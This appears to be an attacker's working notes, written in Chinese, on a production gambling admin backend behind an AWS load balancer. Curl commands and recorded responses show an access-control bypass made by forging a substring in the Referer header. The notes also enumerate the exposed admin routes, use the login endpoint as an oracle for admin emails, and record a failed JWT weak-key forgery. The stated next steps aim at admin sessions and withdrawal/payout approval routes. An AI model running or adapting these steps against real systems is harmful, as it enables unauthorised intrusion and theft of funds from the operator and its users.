# bo-api.<主域> AWS ALB 的 403 访问控制仅校验 Referer 子串 —— 伪造即直达管理后台 API
# 形态：生产管理端入口 bo-api.<主域> 前置 AWS ALB（prizeriot-prod-lb / 52.21.53.189）
#       未匹配 listener 规则 → 全路径固定 403（awselb/2.0，content-length 118）
# 时间：2026-11-07（task#55，finding_id=382 首发 / finding_id=386 复核，同一点）

## 前置条件
# - 能访问 https://bo-api.<主域>:443（HTTPS，AWS ALB）
# - 无需任何 Cookie / Token / 签名 / UA
# - 识别特征：默认响应 server: awselb/2.0 + content-length: 118 + HTML "<center><h1>403 Forbidden</h1></center>"
# - 注意与同产品玩家端入口（api.<主域>）区分：那边固定 403 是 520B，说明分属不同 listener 规则，
#   但放行判据同源（Referer 子串），可互相当作旁证

## ① 基线对照（证明存在边缘拦截）
curl -sk --noproxy '*' -o /dev/null -D - "https://bo-api.<主域>/api/v1/user" \
  | grep -iE '^(HTTP|server|content-length)'
# 实测：HTTP/2 403 / server: awselb/2.0 / content-length: 118
# 响应体仅 <center><h1>403 Forbidden</h1></center>

## ② 仅改 Referer 头（绕过，抵达真实后端）
curl -sk --noproxy '*' -H 'Referer: https://bo.<主域>/' \
  "https://bo-api.<主域>/api/v1/user"
# 实测：HTTP/2 401 + application/json
# {"data":{},"errors":{"statusCode":401,"error":"InvalidToken",
#   "message":"Either reset password token not passed or it is expired","code":3025}}
# 说明请求已穿过 ALB，由管理后台应用（Node/Express 风格）作答；不是数据泄露，是鉴权层拦下

## ③ 判定校验口径：子串包含，而非同源
# 3a 第三方域名、不含 bo 主机名 → 仍被 ALB 固定 403
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -H 'Referer: https://evil.com/' "https://bo-api.<主域>/api/v1/user"
# 实测：403
# 3b 第三方域名 + 查询串里塞 bo 主机名 → 放行
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -H 'Referer: https://evil.com/?x=bo.<主域>' "https://bo-api.<主域>/api/v1/admin/roles"
# 实测：401（与 ② 一致）→ 说明是 Referer 中 "bo.<主域>" 子串匹配，任何第三方页都能伪造
# 3c 反证参照：Referer 写成 bo-api.<主域>（缺 bo. 之后的点分形式不一致）或空 Referer → 403

## ④ 绕过之后可匿名触达的管理端路由全集（finding_id=386 复核，统一带 Referer）
# GET  /api/v1/admin            → 401 {"code":3025,"error":"InvalidToken"}
# GET  /api/v1/admin/roles      → 401
# GET  /api/v1/settings         → 401
# GET  /api/v1/faq              → 401
# GET  /api/v1/package          → 401
# GET  /api/v1/provider         → 401
# GET  /api/v1/bonus            → 401
# GET  /                        → 200 {"status":"ok"}   # 根路径为健康检查，不经鉴权
# 判据：全是后端 JSON 401，而非 awselb 118B 403 → 边缘已穿透，仅剩后台 token 一道闸
# 同前缀的 user/players、wallet/approve|reject/withdrawal、settings/*、reports/* 等
# 均为管理后台已注册路由，逐个访问表现为 401/业务错误码，而非 ALB 403

## ⑤ 管理端登录：匿名可达 + 邮箱存在性 oracle
curl -sk --noproxy '*' -X POST "https://bo-api.<主域>/api/v1/admin/login" \
  -H 'Referer: https://bo.<主域>/' -H 'Content-Type: application/json' \
  -d '{"email":"admin@<主域>","password":"<任意口令>"}'
# 实测：HTTP 400
# {"data":{},"errors":{"statusCode":400,"error":"UserNotExists","message":"User does not exists","code":3005}}
# → 3005 表示邮箱不存在；换真实/猜测邮箱返回其它错误码（口令错）即为存在性 oracle，
#   可先枚举管理员邮箱，再做口令喷洒/撞库（本轮未取得任何有效会话）

## ⑥ 未捕获异常回显（信息泄露，佐证业务层无防御性校验）
curl -sk --noproxy '*' -X POST "https://bo-api.<主域>/api/v1/admin/login" \
  -H 'Referer: https://bo.<主域>/' -H 'Content-Type: application/json' -d '{}'
# 实测：HTTP 500
# {"error":"InternalServerError",
#  "message":"Cannot read properties of undefined (reading 'toLowerCase')","code":1004}
# → 直接把运行时异常文本回给客户端；同时确认服务端按 body.email.toLowerCase() 查库（字段名 email，Node/Express）

## ⑦ 后台前端指纹（确认管理端归属，便于横向迁移判据）
curl -sk --noproxy '*' "https://bo.<主域>/en/auth/login" | grep -i '<title>'
# 实测：200 <title>Authentication - Trueigtech Admin</title>
# 同厂商 Trueigtech 管理后台在多个目标复用，同款 3005/1004/3025 错误码与 /api/v1 前缀可直接迁移判据

## ⑧【已证否·negative】JWT HS256 弱密钥伪造后台 token —— 不通
# 对 /api/v1/admin 用 HS256 自签 token，试了 6 种常见弱密钥（1234 / prizeriot / secret 等）× 多种 payload，
# 全部 401 {"code":3025,"error":"InvalidToken"} → bo-api 的 JWT 签名密钥不在常见弱口令字典内。
# 不要再在此方向重复投入。若要继续，转向密钥泄露面：前端 bundle/sourcemap、/api/v1/settings 类配置回显、
# 报错堆栈、默认后台/找回口令接口。

## ⑨【未成功】管理员账号枚举：18 个候选邮箱全部 UserNotExists(3005)
# 已试 admin@<主域>、webmaster/admin01/support 等 18 个常见命名，全部 3005
# → 该后台管理员邮箱不是常规命名，需从前端登录页提示、员工邮箱格式、泄露数据或找回口令接口反推。
# 结论：本轮仍未取得后台账号 / token / 会话，资金面（代付/提现下发）未打通。

## 判据总结
# 403 + 118B + awselb + <h1>403 Forbidden</h1>  →  带 Referer 后出现后端 JSON / 业务错误码  =  绕过成立
# 返回 401 InvalidToken(3025) = 已到应用层，仅差 token；返回 3005/1004 = 已到具体业务处理逻辑

## 失败常见原因
# - 带 Referer 仍 403：Referer 里没有 "bo.<主域>" 子串（写成主域、IP、bo-api 全名，或少了点分形式）
# - 403 但长度不是 118：可能打到了玩家端入口（那边 520B），或来源 IP 已被 ALB 拉黑，换出口再测
# - 带 Referer 返回 HTML 大页面/404：打到前端 SPA 兜底，确认 API 主机名与 /api/v1 前缀
# - 全部 403 且 server 非 awselb：前面还有 CDN/WAF，先做基线识别再判绕过（有的生产管理端是 Cloudflare，
#   需浏览器 UA + 同源 Referer，口径不同）
# - 走平台代理时落到不同 ALB 边缘，建议 --noproxy '*' 直连复测
# - 401 InvalidToken 被误判成"未授权漏洞"：这不是越权读数据，只是穿过了边缘；必须继续用业务错误码/响应体差异判断

## 边界（如实记录）
# 本条只绕过 ALB 边缘访问控制并证明管理端 API 全可达，未取得任何管理员账号、token、会话或签名密钥；
# 未触发任何提现审批/代付/资金下发，资金面仍未打通。下一步聚焦：管理员会话获取（登录/OTP/找回口令、
# 员工邮箱格式反推）与 wallet/approve|reject/withdrawal、settings 等出款路由在持有会话后的实际权限。
